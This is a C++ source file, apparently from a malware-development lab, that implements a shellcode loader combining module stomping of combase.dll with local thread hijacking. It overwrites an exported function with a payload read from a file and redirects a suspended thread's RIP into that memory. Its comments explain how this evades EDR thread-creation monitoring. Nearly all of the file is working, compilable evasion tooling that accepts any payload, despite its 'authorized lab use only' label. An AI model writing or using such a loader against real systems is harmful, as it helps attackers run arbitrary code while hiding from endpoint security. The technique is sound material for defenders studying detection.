// ===========================================================================
// 2B.1  Module Stomping + Local Thread Hijacking (Part 2B combination)
//       Educational / authorized lab use only.
//
// WHY (PDF 2B.1.2): CreateThread still raises PsSetCreateThreadNotifyRoutine
//   events with a start address to inspect. Instead: stomp combase.dll (2.1)
//   and then REDIRECT an existing thread into the stomped memory:
//     * no new thread at all
//     * RIP points into file-backed combase.dll memory
//     * the thread already has a "legitimate identity"
//
// SACRIFICIAL THREAD (PDF 2B.1.3 step 2): we spawn our own worker that parks
//   in Sleep() forever — a "sleeping thread" is a good candidate per PDF
//   1.3a.6. Hijack steps:
//     SuspendThread -> GetThreadContext(CONTEXT_FULL) -> Ctx.Rip = stomped
//     function -> SetThreadContext -> ResumeThread
//
// BUILD:  cl /EHsc /W4 2B_1_stomping_thread_hijack.cpp /Fe:2B_1_stomping_thread_hijack.exe
// RUN:    2B_1_stomping_thread_hijack.exe [calc.bin]
// PAYLOAD NOTE: with calc.bin the payload ExitProcess'es (clean end). With
//   message.bin you can observe the hijack (MessageBox), but when the payload
//   RETURNS the thread pops a garbage return address and the process dies —
//   hijacking never gave the thread a way back (same behaviour as 1.3a).
//   Observe before it returns.
// ===========================================================================

#include "common.h"

static const char* kDecoyModule   = "combase.dll";
static const char* kSacrificeFunc = "CStdStubBuffer_AddRef";

static DWORD WINAPI SleeperThread(LPVOID) {
    Sleep(INFINITE);  // parked worker: waits to be hijacked
    return 0;
}

int main(int argc, char* argv[]) {
    const char* pszPayloadPath = (argc > 1) ? argv[1] : "calc.bin";

    std::vector<BYTE> payload;
    if (!ReadPayload(pszPayloadPath, payload)) {
        return 1;
    }

    // ---- Part A: stomp the sacrificial function (same steps as 2.1) --------
    HMODULE hModule = LoadLibraryA(kDecoyModule);
    if (!hModule) {
        std::cerr << "[-] LoadLibraryA(\"" << kDecoyModule << "\") failed: "
                  << GetLastError() << "\n";
        return 1;
    }
    PVOID pTarget = reinterpret_cast<PVOID>(GetProcAddress(hModule, kSacrificeFunc));
    if (!pTarget) {
        std::cerr << "[-] GetProcAddress(\"" << kSacrificeFunc << "\") failed: "
                  << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] " << kSacrificeFunc << " at 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(pTarget) << std::dec << "\n";

    DWORD dwOldProtection = 0;
    if (!VirtualProtect(pTarget, payload.size(), PAGE_READWRITE, &dwOldProtection)) {
        std::cerr << "[-] VirtualProtect(RW) failed: " << GetLastError() << "\n";
        return 1;
    }
    memcpy(pTarget, payload.data(), payload.size());
    DWORD dwRestored = 0;
    if (!VirtualProtect(pTarget, payload.size(), dwOldProtection, &dwRestored)) {
        std::cerr << "[-] VirtualProtect(restore) failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] " << kDecoyModule << " stomped with " << payload.size()
              << " bytes\n";

    // ---- Part B: hijack a sleeping worker thread into the stomped memory ---
    DWORD dwThreadId = 0;  // out-parameter: always pass a real address
    HANDLE hWorker = CreateThread(nullptr, 0, SleeperThread, nullptr, 0, &dwThreadId);
    if (!hWorker) {
        std::cerr << "[-] CreateThread(worker) failed: " << GetLastError() << "\n";
        return 1;
    }
    Sleep(200);  // give the worker time to park inside Sleep()
    std::cout << "[+] Worker thread " << dwThreadId
              << " created (parked in Sleep)\n";

    if (SuspendThread(hWorker) == (DWORD)-1) {
        std::cerr << "[-] SuspendThread failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Worker suspended\n";

    CONTEXT ctx = {};
    ctx.ContextFlags = CONTEXT_FULL;  // REQUIRED before GetThreadContext
    if (!GetThreadContext(hWorker, &ctx)) {
        std::cerr << "[-] GetThreadContext failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[i] Worker RIP was 0x" << std::hex << ctx.Rip << std::dec << "\n";

    ctx.Rip = reinterpret_cast<ULONG_PTR>(pTarget);  // hijack RIP -> combase.dll
    if (!SetThreadContext(hWorker, &ctx)) {
        std::cerr << "[-] SetThreadContext failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] RIP redirected into the stomped " << kSacrificeFunc << "\n";

    if (ResumeThread(hWorker) == (DWORD)-1) {
        std::cerr << "[-] ResumeThread failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Worker resumed — payload now runs on a hijacked thread, "
              << "no new thread was created\n";

    WaitForSingleObject(hWorker, INFINITE);
    CloseHandle(hWorker);

    std::cout << "[+] Done\n";
    return 0;
}
